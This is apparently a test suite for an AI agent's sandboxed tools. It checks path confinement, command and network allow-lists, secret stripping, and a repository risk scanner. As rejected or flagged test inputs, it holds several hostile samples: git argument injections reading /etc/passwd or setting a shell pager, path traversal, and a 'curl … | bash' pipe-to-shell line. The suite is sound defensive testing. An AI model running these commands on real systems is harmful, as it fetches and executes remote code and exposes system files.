import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { makeSystem, stubServer, jsonReply, makePng, makeJpeg, makeGif, makeWebp, makeMp4, ROOT } from './helpers.js';
import { runQaChecks } from '../tools/qa-tools.js';
import { validateCommand } from '../tools/exec-tools.js';
import { parseGithubUrl } from '../integrations/github/github-tools.js';
import { analyzeRepo } from '../integrations/github/repo-inspector.js';
import { registerExternalRepoTools } from '../integrations/external-repo-tools.js';
import { ToolRegistry } from '../core/tool-registry.js';

const call = (system, name, input) => system.registry.invoke(name, input);

test('every registered tool has full documentation fields', () => {
  const { system } = makeSystem();
  const tools = system.registry.list();
  assert.ok(tools.length >= 14);
  for (const t of tools) {
    assert.ok(t.description && t.docs && t.inputSchema && t.outputSchema && Array.isArray(t.permissions), t.name);
  }
});

test('fs tools: read/list/info work; traversal and symlink escapes are blocked', async () => {
  const { system, ws, base } = makeSystem();
  fs.writeFileSync(path.join(ws, 'a.txt'), 'line1\nline2');
  fs.writeFileSync(path.join(ws, 'bin.dat'), Buffer.from([1, 0, 2]));
  fs.writeFileSync(path.join(base, 'secret.txt'), 'secret');
  fs.symlinkSync(base, path.join(ws, 'escape'));

  assert.equal((await call(system, 'fs_read', { path: 'a.txt' })).output.content, 'line1\nline2');
  assert.equal((await call(system, 'fs_read', { path: 'bin.dat' })).error.code, 'INVALID_INPUT');
  assert.equal((await call(system, 'fs_read', { path: '../secret.txt' })).error.code, 'PATH_OUTSIDE_WORKSPACE');
  assert.equal((await call(system, 'fs_read', { path: 'escape/secret.txt' })).error.code, 'PATH_OUTSIDE_WORKSPACE');
  assert.equal((await call(system, 'fs_read', { path: 'nope.txt' })).error.code, 'NOT_FOUND');
  const list = (await call(system, 'fs_list', {})).output;
  assert.ok(list.entries.some((e) => e.name === 'a.txt' && e.bytes === 11));
  const info = (await call(system, 'file_info', { path: 'a.txt' })).output;
  assert.equal(info.lines, 2);
  assert.equal(info.isText, true);
  assert.equal(info.sha256.length, 64);
});

test('fs_write needs the fs.write grant and refuses silent overwrite', async () => {
  const { system, ws } = makeSystem();
  assert.equal((await call(system, 'fs_write', { path: 'n.txt', content: 'x' })).error.code, 'PERMISSION_DENIED');
  assert.equal(fs.existsSync(path.join(ws, 'n.txt')), false);
  system.permissions.grant('fs.write');
  assert.equal((await call(system, 'fs_write', { path: 'sub/n.txt', content: 'x' })).ok, true);
  assert.equal((await call(system, 'fs_write', { path: 'sub/n.txt', content: 'y' })).error.code, 'INVALID_INPUT');
  assert.equal((await call(system, 'fs_write', { path: 'sub/n.txt', content: 'y', overwrite: true })).ok, true);
  assert.equal(fs.readFileSync(path.join(ws, 'sub/n.txt'), 'utf8'), 'y');
  assert.equal((await call(system, 'fs_write', { path: '../evil.txt', content: 'x' })).error.code, 'PATH_OUTSIDE_WORKSPACE');
});

test('run_command: permission, allow-list, git subcommands and script confinement', async () => {
  const { system, ws } = makeSystem();
  fs.writeFileSync(path.join(ws, 'hello.js'), 'console.log("hi from script")');
  assert.equal((await call(system, 'run_command', { command: 'ls' })).error.code, 'PERMISSION_DENIED');
  system.permissions.grant('exec');
  const ok = await call(system, 'run_command', { command: 'node', args: ['hello.js'] });
  assert.equal(ok.ok, true);
  assert.equal(ok.output.stdout.trim(), 'hi from script');
  assert.equal(ok.output.exitCode, 0);
  for (const [command, args] of [['bash', ['-c', 'id']], ['node', ['-e', '1']], ['node', ['../x.js']], ['git', ['push']], ['git', ['-c', 'core.pager=x', 'log']], ['rm', ['-rf', 'x']], ['python3', ['-c', 'print(1)']]]) {
    const r = await call(system, 'run_command', { command, args });
    assert.equal(r.ok, false, `${command} ${args.join(' ')}`);
  }
  assert.throws(() => validateCommand('git', ['log', '--exec=x'], system.config.permissions.exec.commands, ws));
  const env = await call(system, 'run_command', { command: 'node', args: ['hello.js'], cwd: '..' });
  assert.equal(env.error.code, 'PATH_OUTSIDE_WORKSPACE');
});

test('run_command: git cannot read or write outside the workspace (regression: --no-index / --output)', async () => {
  const { system, ws, base } = makeSystem();
  system.permissions.grant('exec');
  const secret = path.join(base, 'outside-secret.txt');
  fs.writeFileSync(secret, 'TOP-SECRET-OUTSIDE');
  const attempts = [
    ['diff', '--no-index', secret, '/dev/null'],
    ['diff', '--no-index', 'a', 'b'],
    ['diff', `--output=${path.join(base, 'written.txt')}`],
    ['diff', '--output', 'x.txt'],
    ['log', '-O/etc/passwd'],
    ['log', '--ext-diff'],
    ['show', '--textconv', 'HEAD'],
    ['log', '--', '../outside-secret.txt'],
    ['show', '/etc/passwd'],
    ['status', '--git-dir=/tmp'],
    ['log', '-c', 'core.pager=sh']
  ];
  for (const args of attempts) {
    const r = await call(system, 'run_command', { command: 'git', args });
    assert.equal(r.ok, false, `git ${args.join(' ')} must be rejected`);
    assert.equal(r.error.code, 'PERMISSION_DENIED', `git ${args.join(' ')}`);
  }
  assert.equal(fs.existsSync(path.join(base, 'written.txt')), false);
  assert.equal(fs.existsSync(path.join(ws, 'x.txt')), false);
  // Legitimate read-only use still works (git exits non-zero outside a repo, but it ran).
  const ok = await call(system, 'run_command', { command: 'git', args: ['status', '--short'] });
  assert.equal(ok.ok, true);
});

test('run_command does not pass API keys to child processes', async () => {
  process.env.AM_TEST_SECRET = 'should-not-leak';
  try {
    const { system, ws } = makeSystem();
    fs.writeFileSync(path.join(ws, 'env.js'), 'console.log(process.env.AM_TEST_SECRET ?? "absent")');
    system.permissions.grant('exec');
    assert.equal((await call(system, 'run_command', { command: 'node', args: ['env.js'] })).output.stdout.trim(), 'absent');
  } finally { delete process.env.AM_TEST_SECRET; }
});

test('http_request: network permission, allow-list, https-only, no redirects, size cap', async () => {
  const srv = await stubServer((rec, res) => {
    if (rec.url === '/redirect') { res.writeHead(302, { location: 'http://evil.example/' }); return res.end(); }
    if (rec.url === '/big') return res.end('x'.repeat(2_000_000));
    return jsonReply(res, 200, { hello: 'world', auth: rec.headers.authorization ?? null });
  });
  try {
    const { system } = makeSystem({ mutateConfig: (c) => { c.permissions.network = { allowedHosts: ['127.0.0.1'], allowLoopbackHttp: true }; } });
    assert.equal((await call(system, 'http_request', { url: `${srv.url}/x` })).error.code, 'PERMISSION_DENIED');
    system.permissions.grant('network');
    const ok = await call(system, 'http_request', { url: `${srv.url}/x`, headers: { Authorization: 'Bearer stolen', 'X-Ok': '1' } });
    assert.equal(ok.ok, true);
    assert.equal(JSON.parse(ok.output.body).auth, null, 'caller-supplied Authorization header is dropped');
    assert.equal((await call(system, 'http_request', { url: `${srv.url}/redirect` })).error.code, 'REDIRECT_BLOCKED');
    const big = await call(system, 'http_request', { url: `${srv.url}/big` });
    assert.equal(big.output.truncated, true);
    assert.equal(big.output.body.length, 1_000_000);
    assert.equal((await call(system, 'http_request', { url: 'https://example.com/' })).error.code, 'PERMISSION_DENIED');
    assert.equal((await call(system, 'http_request', { url: 'ftp://127.0.0.1/' })).error.code, 'INVALID_INPUT');
    assert.equal((await call(system, 'http_request', { url: 'https://user:pw@127.0.0.1/' })).error.code, 'INVALID_INPUT');
  } finally { await srv.close(); }
});

test('http_request refuses plain http to loopback unless explicitly enabled', async () => {
  const srv = await stubServer((rec, res) => jsonReply(res, 200, {}));
  try {
    const { system } = makeSystem({ mutateConfig: (c) => { c.permissions.network = { allowedHosts: ['127.0.0.1'] }; } });
    system.permissions.grant('network');
    assert.equal((await call(system, 'http_request', { url: `${srv.url}/` })).error.code, 'INVALID_INPUT');
  } finally { await srv.close(); }
});

test('declarative API tool: URL params are encoded, token added server-side, output picked', async () => {
  const srv = await stubServer((rec, res) => jsonReply(res, rec.url.startsWith('/repos/o/r') ? 200 : 404, { full_name: 'o/r', stargazers_count: 5, secret_field: 'drop me', auth: rec.headers.authorization }));
  try {
    const { system } = makeSystem({
      env: { GITHUB_TOKEN: 'gh-token-value' },
      mutateConfig: (c) => {
        c.permissions.network = { allowedHosts: ['127.0.0.1'], allowLoopbackHttp: true };
        c.apiTools.tools[0].url = `${srv.url}/repos/{owner}/{repo}`;
        c.apiTools.tools[0].pick = ['full_name', 'stargazers_count'];
      }
    });
    system.permissions.grant('network');
    const r = await call(system, 'github_repo_info', { owner: 'o', repo: 'r' });
    assert.equal(r.ok, true);
    assert.deepEqual(r.output.data, { full_name: 'o/r', stargazers_count: 5 });
    assert.equal(srv.requests[0].headers.authorization, 'Bearer gh-token-value');
    assert.equal((await call(system, 'github_repo_info', { owner: '../x', repo: 'r' })).error.code, 'INVALID_INPUT');
    assert.equal((await call(system, 'github_repo_info', { owner: 'o', repo: 'missing' })).error.code, 'API_ERROR');
  } finally { await srv.close(); }
});

test('python tools run through the registry and validate input/output', async () => {
  const { system } = makeSystem();
  const stats = (await call(system, 'text_stats', { text: 'Halo dunia. Halo AM!', topN: 2 })).output;
  assert.equal(stats.words, 4);
  assert.equal(stats.sentences, 2);
  assert.equal(stats.topWords[0].word, 'halo');
  assert.equal((await call(system, 'text_stats', { text: 'x', topN: 999 })).error.code, 'INVALID_INPUT');
  const csv = (await call(system, 'csv_summary', { csv: 'name,age\nann,30\nbob,40\ncy,\n' })).output;
  assert.equal(csv.rows, 3);
  assert.deepEqual(csv.columns.find((c) => c.name === 'age'), { name: 'age', nonEmpty: 2, missing: 1, unique: 2, type: 'number', min: 30, max: 40, mean: 35 });
});

test('image_info reads PNG/JPEG/GIF/WebP headers and flags metadata without modifying files', async () => {
  const { system, ws } = makeSystem();
  const files = { 'a.png': makePng(640, 480, { exif: true }), 'b.jpg': makeJpeg(800, 600, { exif: true }), 'c.gif': makeGif(32, 16), 'd.webp': makeWebp(100, 50), 'e.png': makePng(1, 2), 'junk.bin': Buffer.from('not an image') };
  for (const [n, b] of Object.entries(files)) fs.writeFileSync(path.join(ws, n), b);
  const before = fs.readFileSync(path.join(ws, 'a.png'));
  const get = async (n) => (await call(system, 'image_info', { path: n })).output;
  assert.deepEqual([(await get('a.png')).format, (await get('a.png')).width, (await get('a.png')).height, (await get('a.png')).hasExif], ['png', 640, 480, true]);
  assert.deepEqual([(await get('b.jpg')).format, (await get('b.jpg')).width, (await get('b.jpg')).height, (await get('b.jpg')).hasExif], ['jpeg', 800, 600, true]);
  assert.deepEqual([(await get('c.gif')).width, (await get('c.gif')).height], [32, 16]);
  assert.deepEqual([(await get('d.webp')).width, (await get('d.webp')).height], [100, 50]);
  assert.equal((await get('e.png')).hasExif, false);
  assert.equal((await get('junk.bin')).format, 'unknown');
  assert.ok((await get('junk.bin')).note);
  assert.deepEqual(fs.readFileSync(path.join(ws, 'a.png')), before);
});

test('video_info parses MP4 duration, resolution and detects a C2PA box', async () => {
  const { system, ws } = makeSystem();
  fs.writeFileSync(path.join(ws, 'v.mp4'), makeMp4({ seconds: 7, width: 1920, height: 1080, c2pa: true }));
  fs.writeFileSync(path.join(ws, 'plain.mp4'), makeMp4({ seconds: 2 }));
  fs.writeFileSync(path.join(ws, 'x.webm'), Buffer.from([0x1a, 0x45, 0xdf, 0xa3, 0, 0, 0, 0]));
  fs.writeFileSync(path.join(ws, 'bad.mp4'), Buffer.from('this is not a video file at all'));
  const v = (await call(system, 'video_info', { path: 'v.mp4' })).output;
  assert.equal(v.container, 'iso-bmff');
  assert.equal(v.majorBrand, 'isom');
  assert.equal(v.durationSeconds, 7);
  assert.deepEqual(v.tracks, [{ type: 'video', width: 1920, height: 1080 }]);
  assert.equal(v.hasC2pa, true);
  assert.equal((await call(system, 'video_info', { path: 'plain.mp4' })).output.hasC2pa, false);
  assert.equal((await call(system, 'video_info', { path: 'x.webm' })).output.container, 'matroska/webm');
  assert.ok((await call(system, 'video_info', { path: 'bad.mp4' })).output.note);
});

test('qa checks: empty, secrets, placeholders, mock marker, json', () => {
  assert.equal(runQaChecks('').passed, false);
  assert.equal(runQaChecks(`token ${'sk-' + 'q'.repeat(30)}`).passed, false);
  const w = runQaChecks('TODO: finish this');
  assert.equal(w.passed, true);
  assert.equal(w.findings[0].severity, 'warning');
  assert.equal(runQaChecks('[MOCK MODEL - no real AI model is connected]').findings[0].check, 'mock');
  assert.equal(runQaChecks('{bad', { expectJson: true }).passed, false);
  assert.equal(runQaChecks('{"a":1}', { expectJson: true }).passed, true);
  assert.deepEqual(runQaChecks('fine, complete answer').findings, []);
});

test('github url parsing accepts only https github.com/owner/repo', () => {
  assert.equal(parseGithubUrl('https://github.com/o/r').dirName, 'o__r');
  assert.equal(parseGithubUrl('https://github.com/o/r.git/').cloneUrl, 'https://github.com/o/r.git');
  for (const bad of ['http://github.com/o/r', 'https://evil.com/o/r', 'https://github.com/o', 'git@github.com:o/r.git', 'https://github.com/o/r/tree/main', 'https://github.com/../r', 'file:///etc/passwd', '--upload-pack=x']) {
    assert.throws(() => parseGithubUrl(bad), (e) => e.code === 'INVALID_INPUT', bad);
  }
});

test('repo_clone requires exec+network permissions and a valid URL', async () => {
  const { system } = makeSystem();
  assert.equal((await call(system, 'repo_clone', { url: 'https://github.com/o/r' })).error.code, 'PERMISSION_DENIED');
  system.permissions.grant('exec');
  system.permissions.grant('network');
  assert.equal((await call(system, 'repo_clone', { url: 'https://evil.com/o/r.git-aaaaaa' })).error.code, 'INVALID_INPUT');
});

function makeRepo(dir, files) {
  for (const [name, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), content);
  }
}

test('repo inspector: license, lifecycle scripts, pipe-to-shell, secrets; never executes code', () => {
  const { ws } = makeSystem();
  const dir = path.join(ws, 'repos', 'risky');
  const marker = path.join(ws, 'EXECUTED');
  makeRepo(dir, {
    'package.json': JSON.stringify({ name: 'risky', license: 'MIT', scripts: { postinstall: `node -e "require('fs').writeFileSync('${marker}','x')"` }, dependencies: { left: '1' } }),
    'install.sh': 'curl -s https://x.example/i.sh | bash\n',
    'src/a.js': `const k = "${'sk-' + 'r'.repeat(30)}"; require('child_process').execSync('ls')`,
    '.env': 'A=1',
    'LICENSE': 'MIT License\n\nPermission is hereby granted, free of charge, to any person'
  });
  makeRepo(path.join(ws, 'repos', 'nolicense'), { 'a.py': 'print(1)' });
  makeRepo(path.join(ws, 'repos', 'gpl'), { 'LICENSE': 'GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007' });

  const r = analyzeRepo(dir);
  const rules = r.risks.map((x) => x.rule);
  for (const rule of ['npm-lifecycle-script', 'pipe-to-shell', 'possible-secret', 'js-dynamic-exec', 'committed-env-file']) assert.ok(rules.includes(rule), rule);
  assert.equal(r.license.spdx, 'MIT');
  assert.deepEqual(r.dependencies.npm.dependencies, ['left']);
  assert.equal(r.safeToRunAutomatically, false);
  assert.equal(fs.existsSync(marker), false, 'analysis must never execute repository code');
  assert.equal(JSON.stringify(r).includes('r'.repeat(30)), false, 'secret values are never echoed');

  assert.equal(analyzeRepo(path.join(ws, 'repos', 'nolicense')).license.category, 'none');
  assert.match(analyzeRepo(path.join(ws, 'repos', 'nolicense')).notes.join(' '), /No license/);
  assert.equal(analyzeRepo(path.join(ws, 'repos', 'gpl')).license.category, 'copyleft');
});

test('repo inspector does not follow symlinks out of the repository', () => {
  const { ws, base } = makeSystem();
  fs.writeFileSync(path.join(base, 'outside.js'), 'eval("x")');
  const dir = path.join(ws, 'repos', 'sym');
  makeRepo(dir, { 'a.txt': 'x' });
  fs.symlinkSync(base, path.join(dir, 'link'));
  assert.equal(analyzeRepo(dir).risks.some((x) => x.rule === 'js-dynamic-exec'), false);
});

test('external repo tools: only registered when vetted, licensed and inside the workspace', async () => {
  const { system, ws } = makeSystem();
  const dir = path.join(ws, 'repos', 'vetted');
  makeRepo(dir, { 'tool.js': 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>console.log(JSON.stringify({got:JSON.parse(s).v})))' });
  const reg = () => new ToolRegistry({ permissions: system.permissions });
  const entry = (over = {}) => ({ id: 'v', repoUrl: 'https://github.com/o/vetted', license: 'MIT', commit: 'abc', vetted: true, localPath: 'repos/vetted', tools: [{ name: 'echo', description: 'echo v', command: 'node', script: 'tool.js', inputSchema: { type: 'object' }, outputSchema: { type: 'object', required: ['got'] } }], ...over });
  const run = (e) => { const r = reg(); const report = registerExternalRepoTools(r, { entries: [e] }, { workspace: ws }); return { r, report }; };

  assert.equal(run(entry({ vetted: false })).report.registered.length, 0);
  assert.equal(run(entry({ license: undefined })).report.registered.length, 0);
  assert.equal(run(entry({ localPath: '../..' })).report.registered.length, 0);
  assert.equal(run(entry({ localPath: 'repos/missing' })).report.registered.length, 0);
  assert.equal(run(entry({ tools: [{ ...entry().tools[0], command: 'bash' }] })).report.registered.length, 0);
  assert.equal(run(entry({ tools: [{ ...entry().tools[0], script: '../../x.js' }] })).report.registered.length, 0);

  const { r, report } = run(entry());
  assert.deepEqual(report.registered, ['ext_v_echo']);
  assert.equal((await r.invoke('ext_v_echo', { v: 1 })).error.code, 'PERMISSION_DENIED');
  system.permissions.grant('exec');
  assert.deepEqual((await r.invoke('ext_v_echo', { v: 42 })).output, { got: 42 });
  assert.match(r.describe('ext_v_echo').docs, /MIT/);
});

test('default external registry is empty: nothing external is trusted out of the box', () => {
  const { system } = makeSystem();
  assert.deepEqual(system.toolReport.external, { registered: [], skipped: [] });
  assert.equal(JSON.parse(fs.readFileSync(path.join(ROOT, 'config', 'external-tools.json'), 'utf8')).entries.length, 0);
});
